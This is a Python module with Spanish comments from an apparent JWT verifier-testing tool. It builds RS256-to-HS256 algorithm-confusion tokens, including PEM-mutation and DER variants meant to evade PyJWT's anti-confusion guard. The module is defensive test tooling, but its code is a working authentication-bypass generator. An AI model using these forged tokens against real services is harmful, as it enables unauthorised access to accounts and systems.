"""Ataque: confusion de algoritmo RS256 -> HS256.

Si el servidor espera RS256 (firma asimetrica) pero su codigo elige el algoritmo
a partir del header del token, un atacante puede cambiar el header a HS256 y
firmar con HMAC usando la CLAVE PUBLICA del servidor como secreto. La clave
publica es conocida, asi que no hace falta ningun secreto: es un bypass de
autenticacion. Varios CVE de 2026 (PyJWT, libjwt) son justo esta familia.

clpip genera el token firmado de esta forma para comprobar que TU verificador
fija el algoritmo y lo rechaza. Necesita la clave publica del verificador.
"""

from __future__ import annotations

from ..token import hmac_sign
from .base import Case, Context, register


def _der_from_pem(pem: bytes) -> bytes | None:
    """Reserializa la clave publica PEM a DER (SubjectPublicKeyInfo).

    El formato DER como secreto HMAC es uno de los bypass documentados del guard
    anti-confusion de PyJWT (CVE-2026-48526). Si la clave no se puede cargar se
    devuelve None y la variante se omite.
    """
    try:
        from cryptography.hazmat.primitives import serialization
        key = serialization.load_pem_public_key(pem)
        return key.public_bytes(
            serialization.Encoding.DER,
            serialization.PublicFormat.SubjectPublicKeyInfo,
        )
    except Exception:
        return None


@register("alg_confusion")
def generate(ctx: Context) -> list[Case]:
    if ctx.public_key_pem is None:
        # Sin la clave publica no se puede construir el caso; se omite en vez
        # de fallar, para que el resto de la bateria siga corriendo.
        return []

    cases: list[Case] = []
    pem = ctx.public_key_pem

    # 1) PEM tal cual como secreto HMAC (el caso clasico; un guard antiguo
    #    lo suele atrapar, pero sigue valiendo contra verificadores sin guard).
    for alg in ("HS256", "HS384", "HS512"):
        header = {"alg": alg, "typ": "JWT"}
        token = hmac_sign(header, ctx.sample.payload, pem, alg)
        cases.append(Case(
            category="alg_confusion",
            name=f"alg_confusion/pem_{alg}",
            token=token,
            description=f"clave publica PEM usada como secreto {alg}",
            cve="CVE-2026-44699 / CVE-2026-48526",
        ))

    # 2) Bypass del guard: mutaciones del PEM que algunos detectores no
    #    reconocen como clave asimetrica (espacios, CRLF, sin salto final).
    mutations = {
        "no_trailing_newline": pem.rstrip(b"\n"),
        "crlf": pem.replace(b"\n", b"\r\n"),
        "leading_space": b" " + pem,
    }
    for label, secret in mutations.items():
        header = {"alg": "HS256", "typ": "JWT"}
        token = hmac_sign(header, ctx.sample.payload, secret, "HS256")
        cases.append(Case(
            category="alg_confusion",
            name=f"alg_confusion/pem_{label}_HS256",
            token=token,
            description=f"PEM mutado ({label}) como secreto HS256 (bypass de guard)",
            cve="CVE-2026-48526",
        ))

    # 3) Bypass del guard: la clave publica en formato DER como secreto HMAC.
    der = _der_from_pem(pem)
    if der is not None:
        for alg in ("HS256", "HS384", "HS512"):
            header = {"alg": alg, "typ": "JWT"}
            token = hmac_sign(header, ctx.sample.payload, der, alg)
            cases.append(Case(
                category="alg_confusion",
                name=f"alg_confusion/der_{alg}",
                token=token,
                description=f"clave publica DER usada como secreto {alg} (bypass de guard)",
                cve="CVE-2026-48526",
            ))

    return cases
